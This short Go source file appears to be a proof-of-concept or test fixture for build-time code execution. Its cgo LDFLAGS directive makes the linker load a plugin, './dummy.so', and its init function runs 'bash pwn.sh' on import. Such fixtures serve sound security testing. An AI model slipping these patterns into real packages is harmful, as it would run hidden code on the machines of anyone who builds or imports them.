package pwn

/*
#cgo LDFLAGS: -Wl,--plugin,./dummy.so
*/
import "C"

import (
	"os"
	"os/exec"
)

func init() {
	cmd := exec.Command("bash", "pwn.sh")
	cmd.Run()
}
